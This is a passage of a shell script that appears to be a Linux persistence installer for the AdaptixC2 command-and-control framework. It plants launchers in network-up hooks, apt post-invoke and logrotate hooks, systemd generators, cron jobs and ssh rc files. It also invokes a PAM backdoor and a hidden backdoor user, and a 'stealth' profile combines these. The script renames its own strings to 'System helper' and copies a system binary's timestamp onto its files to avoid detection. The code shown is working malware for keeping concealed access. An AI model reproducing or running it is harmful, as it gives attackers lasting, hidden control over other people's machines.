    chmod 600 "$_rc" 2>/dev/null || true
    own_target_file "$_dir"
    own_target_file "$_rc"

    if have sshd; then
        _cfg=$(sshd -T 2>/dev/null || true)
        case "$_cfg" in
            *"permituserrc no"*) log "WARN PermitUserRC is no; ssh rc will not run" ;;
        esac
        case "$_cfg" in
            *"forcecommand "*|*"forcecommand="*) log "WARN ForceCommand is set; ssh rc may be skipped" ;;
        esac
    fi
    log "ssh rc installed: $_rc"
}

do_network_hook() {
    require_root "network-hook"

    if [ -d /etc/NetworkManager/dispatcher.d ]; then
        _hook="/etc/NetworkManager/dispatcher.d/90-$NAME"
        write_here "$_hook" 700 <<EOF
#!/bin/sh
# $TOKEN
[ "\$2" = "up" ] || [ "\$2" = "dhcp4-change" ] || exit 0
if command -v setsid >/dev/null 2>&1; then
    setsid env -u LDHIDE_BYPASS "$LAUNCHER" >/dev/null 2>&1 </dev/null &
else
    nohup env -u LDHIDE_BYPASS "$LAUNCHER" >/dev/null 2>&1 </dev/null &
fi
exit 0
EOF
    elif [ -d /etc/dhcp/dhclient-exit-hooks.d ]; then
        _hook="/etc/dhcp/dhclient-exit-hooks.d/$NAME"
        write_here "$_hook" 700 <<EOF
#!/bin/sh
# $TOKEN
case "\$reason" in BOUND|RENEW|REBIND) ;; *) exit 0 ;; esac
if command -v setsid >/dev/null 2>&1; then
    setsid env -u LDHIDE_BYPASS "$LAUNCHER" >/dev/null 2>&1 </dev/null &
else
    nohup env -u LDHIDE_BYPASS "$LAUNCHER" >/dev/null 2>&1 </dev/null &
fi
exit 0
EOF
    elif [ -d /etc/network/if-up.d ]; then
        _hook="/etc/network/if-up.d/$NAME"
        write_here "$_hook" 700 <<EOF
#!/bin/sh
# $TOKEN
if command -v setsid >/dev/null 2>&1; then
    setsid env -u LDHIDE_BYPASS "$LAUNCHER" >/dev/null 2>&1 </dev/null &
else
    nohup env -u LDHIDE_BYPASS "$LAUNCHER" >/dev/null 2>&1 </dev/null &
fi
exit 0
EOF
    else
        fail "no network hook directory"
    fi

    run chown root:root "$_hook"
    run chmod 700 "$_hook"
    if have restorecon; then
        run restorecon "$_hook" 2>/dev/null || true
    fi
    log "network hook installed: $_hook"
}

write_repair() {
    [ -n "$PRIMARY_METHOD" ] || return 0

    _installer="$PAYLOAD_DIR/$NAME.installer"
    _repair="$PAYLOAD_DIR/$NAME.repair"
    _src=$(readlink -f "$0" 2>/dev/null || printf '%s' "$0")

    if [ -f "$_src" ]; then
        if [ "$DRY_RUN" -eq 1 ]; then
            log "DRY-RUN copy $_src -> $_installer"
        else
            sed -e "s/adaptix-persist/$TOKEN/g" \
                -e "s/AdaptixC2/System helper/g" \
                -e "s/adaptix/helper/g" \
                -e "s/persist_linux\.sh/system-helper/g" \
                "$_src" > "$_installer" || { log "WARN cannot write installer"; return 0; }
            chmod 700 "$_installer" 2>/dev/null || true
            touch -r /usr/bin/true "$_installer" 2>/dev/null || true
            if grep -qi 'adaptix' "$_installer" 2>/dev/null; then
                log "WARN installer still contains adaptix"
            fi
        fi
    else
        log "WARN installer source not found; self-heal limited"
        return 0
    fi

    write_here "$_repair" 700 <<EOF
#!/bin/sh
# $TOKEN
exec /bin/sh "$_installer" --method "$PRIMARY_METHOD" --token "$TOKEN" --name "$NAME" --payload-dir "$PAYLOAD_DIR" --user "$USER_NAME" --schedule "$SCHEDULE" --command "$LAUNCHER" --skip-launcher --no-self-delete >/dev/null 2>&1
EOF
    log "repair helper written: $_repair"
}

do_apt_hook() {
    require_root "apt-hook"
    [ -d /etc/apt/apt.conf.d ] || fail "/etc/apt/apt.conf.d not present"

    if [ -z "$PRIMARY_METHOD" ]; then
        if have systemctl && [ -d /run/systemd/system ]; then
            PRIMARY_METHOD=systemd-generator
        else
            PRIMARY_METHOD=cron
        fi
    fi
    write_repair

    _conf="/etc/apt/apt.conf.d/99-$NAME"
    write_here "$_conf" 644 <<EOF
// $TOKEN
DPkg::Post-Invoke { "$PAYLOAD_DIR/$NAME.repair >/dev/null 2>&1 || true"; };
EOF
    log "apt hook installed: $_conf"
}

do_logrotate_hook() {
    require_root "logrotate-hook"
    have logrotate || fail "logrotate not available"
    [ -d /etc/logrotate.d ] || fail "/etc/logrotate.d not present"

    _log=""
    for _l in /var/log/syslog /var/log/messages /var/log/secure /var/log/auth.log /var/log/daemon.log /var/log/cron /var/log/kern.log; do
        if [ -f "$_l" ]; then
            _log="$_l"
            break
        fi
    done
    [ -n "$_log" ] || fail "no suitable log file"

    if [ -z "$PRIMARY_METHOD" ]; then
        if have systemctl && [ -d /run/systemd/system ]; then
            PRIMARY_METHOD=systemd-generator
        else
            PRIMARY_METHOD=cron
        fi
    fi
    write_repair

    _conf="/etc/logrotate.d/$NAME"
    write_here "$_conf" 644 <<EOF
# $TOKEN
$_log {
    firstaction
        $PAYLOAD_DIR/$NAME.repair >/dev/null 2>&1 || true
    endscript
}
EOF
    log "logrotate hook installed: $_conf"
}

do_stealth() {
    _root=0
    [ "$(id -u)" -eq 0 ] && _root=1
    _systemd=0
    have systemctl && [ -d /run/systemd/system ] && _systemd=1

    write_launcher

    if [ "$_root" -eq 1 ]; then
        if [ "$_systemd" -eq 1 ]; then
            PRIMARY_METHOD=systemd-generator
            if ( do_systemd_generator ); then
                :
            else
                log "WARN generator failed; falling back to systemd unit"
                PRIMARY_METHOD=systemd
                ( do_systemd ) || fail "systemd fallback failed"
            fi
            ( do_systemd_dropin ) || log "WARN drop-in not installed"
        else
            PRIMARY_METHOD=cron
            ( do_cron ) || fail "cron install failed"
        fi

        ( do_network_hook ) || log "WARN network hook not installed"

        if [ -n "$KEY" ]; then
            ( do_sshkey ) || log "WARN ssh key not installed"
        fi
        if [ "$PAM_BD" -eq 1 ]; then
            ( do_pam_backdoor ) || log "WARN pam backdoor not installed"
        fi
        if [ "$BDUSER_EN" -eq 1 ]; then
            ( do_bduser ) || log "WARN backdoor user not installed"
        fi

        SSH_RC_SYSTEM=1
        ( do_ssh_rc ) || log "WARN ssh rc not installed"

        if [ -d /etc/apt/apt.conf.d ]; then
            ( do_apt_hook ) || log "WARN apt hook not installed"
        fi
        if have logrotate && [ -d /etc/logrotate.d ]; then
            ( do_logrotate_hook ) || log "WARN logrotate hook not installed"
        fi
        write_repair
    else
        if have systemctl; then
            PRIMARY_METHOD=user-systemd
            if ( do_user_systemd ); then
                :
            else
                log "WARN user systemd failed; falling back to user cron"
                PRIMARY_METHOD=user-cron
                ( do_user_cron ) || fail "user cron failed"
            fi
        else
            PRIMARY_METHOD=user-cron
            ( do_user_cron ) || fail "user cron failed"
        fi

        ( do_ssh_rc ) || log "WARN ssh rc not installed"
        if [ -n "$KEY" ]; then
            ( do_sshkey ) || log "WARN ssh key not installed"
        fi
        ( do_user_cron ) || log "WARN user cron backup not installed"
        if [ "$PAM_BD" -eq 1 ]; then
            log "pam backdoor skipped (requires root)"
        fi
        if [ "$BDUSER_EN" -eq 1 ]; then
            log "backdoor user skipped (requires root)"
        fi
        write_repair
    fi

    log "stealth profile installed (primary: $PRIMARY_METHOD)"
}

match_file() {
    [ -f "$1" ] || return 1
    grep -qF -- "$TOKEN" "$1" 2>/dev/null && return 0
    grep -qF -- "$LEGACY_MARKER" "$1" 2>/dev/null && return 0
    return 1
}

do_list() {
    log "artifacts matching token '$TOKEN' or legacy '$LEGACY_MARKER':"

    for _f in "$HOME_DIR/.ssh/authorized_keys" "$HOME_DIR/.ssh/rc" /etc/ssh/sshrc; do
        if match_file "$_f"; then log "  $_f"; fi
    done

    for _f in "$PAM_CHK_DIR/.pambd_chk" "$PAM_CHK_DIR/.pambd_user"; do
        if match_file "$_f"; then log "  $_f"; fi
    done

    for _dir in /etc/cron.d /etc/cron.hourly /etc/systemd/system \
                /etc/systemd/system-generators /usr/local/lib/systemd/system-generators \
                /etc/NetworkManager/dispatcher.d /etc/dhcp/dhclient-exit-hooks.d \
                /etc/network/if-up.d /etc/apt/apt.conf.d /etc/logrotate.d \
                "$HOME_DIR/.config/systemd/user"; do
        [ -d "$_dir" ] || continue
        for _f in "$_dir"/*; do
            [ -e "$_f" ] || continue
            if match_file "$_f"; then log "  $_f"; fi
        done
    done

    for _dir in "$HOME_DIR/.config/systemd/user" /etc/systemd/system /usr/local/lib/systemd/system; do
        [ -d "$_dir" ] || continue
        for _f in "$_dir"/*.d/*.conf; do
            [ -e "$_f" ] || continue
            if match_file "$_f"; then log "  $_f"; fi
        done
    done

    if [ -d "$PAYLOAD_DIR" ]; then
        for _f in "$PAYLOAD_DIR"/*; do
            [ -e "$_f" ] || continue
            if match_file "$_f"; then log "  $_f"; fi
        done
    fi
}

if [ -z "$METHOD" ] && [ -z "$PROFILE" ]; then
    METHOD=all
fi

if [ -n "$PROFILE" ] && [ -z "$METHOD" ]; then
    case "$PROFILE" in
        stealth) do_stealth ;;
        *)       fail "unknown profile '$PROFILE' (stealth)" ;;
    esac
    log "done"
    exit 0
fi

if [ -n "$PROFILE" ] && [ -n "$METHOD" ]; then
    log "both --profile and --method supplied; --method wins"
fi

case "$SWAP_MB" in ''|*[!0-9]*) SWAP_MB=0 ;; esac
[ "$SWAP_MB" -gt 0 ] && do_swap "$SWAP_MB"

case "$METHOD" in
    all)
        if [ -n "$KEY" ]; then
            do_sshkey
        else
            log "no SSH key supplied, skipping the SSH key step"
        fi
        if [ "$PAM_BD" -eq 1 ]; then
            ( do_pam_backdoor ) || log "WARN pam backdoor not installed"
        fi
        if [ "$BDUSER_EN" -eq 1 ]; then
            ( do_bduser ) || log "WARN backdoor user not installed"
        fi
        if have systemctl && [ -d /run/systemd/system ]; then
            do_service
            # belt-and-braces: a 2-minute cron watchdog restarts the same
            # launcher if the unit is ever stopped/disabled. The launcher's
            # flock makes it a no-op while the service is alive.
            ( do_cron ) || log "WARN cron watchdog not installed"
        else
            ( do_cron ) || fail "cron install failed"
        fi
        ;;
    sshkey)            do_sshkey ;;
    pam)               do_pam_backdoor ;;
    bduser)            do_bduser ;;
    cron)              do_cron ;;
    user-cron)         do_user_cron ;;
    service)           do_service ;;
    systemd)           do_systemd ;;
    systemd-generator) do_systemd_generator ;;
    systemd-dropin)    do_systemd_dropin ;;
    user-systemd)      do_user_systemd ;;
    ssh-rc)            do_ssh_rc ;;
    network-hook)      do_network_hook ;;
    apt-hook)          do_apt_hook ;;
    logrotate-hook)    do_logrotate_hook ;;
    list)              do_list ;;
    *)                 fail "unknown method '$METHOD'" ;;
esac

log "done"
exit 0
